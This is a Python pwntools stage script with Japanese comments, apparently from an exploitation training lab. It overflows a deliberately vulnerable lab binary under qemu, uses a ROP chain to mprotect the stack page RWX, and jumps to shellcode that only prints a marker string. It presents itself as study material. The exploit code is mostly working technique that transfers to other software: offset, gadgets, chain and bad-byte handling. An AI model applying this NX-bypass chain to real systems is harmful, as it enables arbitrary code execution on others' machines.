"""exploit_mprotect.py の段階。"""
from .common import *  # noqa: F401,F403

from . import marker as stage_marker
# -*- coding: utf-8 -*-
"""x86_64 版 Lv1-qemu: NX を有効にしたまま mprotect で実行時に外す。

qemu-user はゲストのスタックを常に rw- でマップし、`-z execstack` を見ない。だから
「スタックのシェルコードを走らせる」Lv1 は qemu 越しでは実演できない（SIGSEGV）。
この段階は、ROP で **スタック自身のページ** を RWX にしてから `jmp rsp` で
ペイロード後方のシェルコードへ渡す。スタックのアドレスは知らなくてよい。

  gadget_stack_page : push rsp / pop rdi / and rdi, -4096    （rsp のページを rdi へ）
  gadget_jmp_rsp    : jmp rsp                                 （mprotect の直後に置く）

題材は hello_mprotect（NX 有効・No PIE・カナリア無し）。libc のベースは qemu の
/proc/<pid>/maps から取る。scanf は空白文字で切れるので、ペイロードに 0x09-0x0d /
0x20 が混じったらプロセスごとやり直す（ASLR で libc のアドレスが変わる）。

学習・検証目的のみ。自分が管理している環境でのみ実行すること。
"""




BIN = "hello_mprotect"
OFFSET = 264                  # buf[256] + 保存 rbp[8]
BAD = set(b"\t\n\x0b\x0c\r ")


def shellcodes():
    """空白バイトを含まないシェルコード候補を作る（nop の数で配置をずらして探す）。"""
    # グローバルの arch に頼らない（import 順でアセンブラが変わる。T432）。
    with context.local(arch="amd64", os="linux"):
        base = asm("""
            mov rax, 1
            mov rdi, 1
            lea rsi, [rip + msg]
            mov rdx, 18
            syscall
            mov rax, 60
            xor rdi, rdi
            syscall
        msg:
            .ascii "PWNED_MPROTECT_X64"
        """)
    for pad in range(0, 64):
        sc = b"\x90" * pad + base
        if not any(b in BAD for b in sc):
            yield sc


def attempt(sc):
    elf = ELF(f"x64/{BIN}", checksec=False)
    c = elf.symbols
    libc = ELF(LIBC_PATH, checksec=False)

    io = spawn(BIN, no_aslr=False)
    # qemu は動的リンカの解決が遅れるので、ゲストの libc が maps に現れるまで待つ
    base = None
    for _ in range(100):
        base = libc_base(io.pid)
        if base is not None:
            break
        time.sleep(0.05)
    if base is None:
        io.close()
        return None
    libc.address = base

    chain = flat_arch(
        p64(c["gadget_stack_page"]),          # rdi = rsp & ~0xfff
        p64(c["gadget_pop_rsi"]), p64(0x3000),   # 0x2000 は 2 バイト目が空白なので避ける
        p64(c["gadget_pop_rdx"]), p64(7),     # PROT_READ|WRITE|EXEC
        p64(libc.symbols["mprotect"]),
        p64(c["gadget_jmp_rsp"]),             # ← この先のシェルコードへ
        sc,
    )
    payload = flat_arch(b"A" * OFFSET, chain)
    if any(b in BAD for b in payload):
        io.close()
        return False                      # 空白が混じった。ASLR で値が変わるのでやり直す

    io.sendline(payload)                  # scanf が 1 行として食う
    io.shutdown("send")                   # EOF → ループ終了 → main が ret
    out = io.recvall(timeout=5)
    io.close()
    print(out[-120:])
    return stage_marker(17).encode() in out  # 文字列はシェルコード内（台帳の外）


def main():
    for sc in shellcodes():               # 空白を含まないシェルコードを選ぶ
        for i in range(1, 41):
            r = attempt(sc)
            if r is None:
                log.failure("libc のベースが読めなかった")
                return False
            if r:
                log.success("スタックのページを mprotect して jmp rsp で実行できた (attempt %d)", i)
                return True
        log.info("このシェルコード配置では当たらなかったので、nop を増やしてやり直す")
    return False


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    旧スクリプトの `main()` は「成功なら return 0 / 失敗なら return 1」のもの、
    何も返さず print で終わるもの、`sys.exit(0/1)` で終わるものが混在しているので、
    3つとも同じ意味に畳む（None は成功、SystemExit はそのコード）。
    """
    try:
        rc = main()
    except SystemExit as e:
        rc = e.code if isinstance(e.code, int) else (0 if e.code is None else 1)
    if rc is None:            # 判定を返していない main は失敗扱い（以前は成功にしていた）
        log.failure("main() が成否を返していない（run() が判定できない）")
        return False
    if isinstance(rc, bool):  # True/False を返す段階（mprotect）
        return rc
    return rc == 0            # 0/1 を返す段階
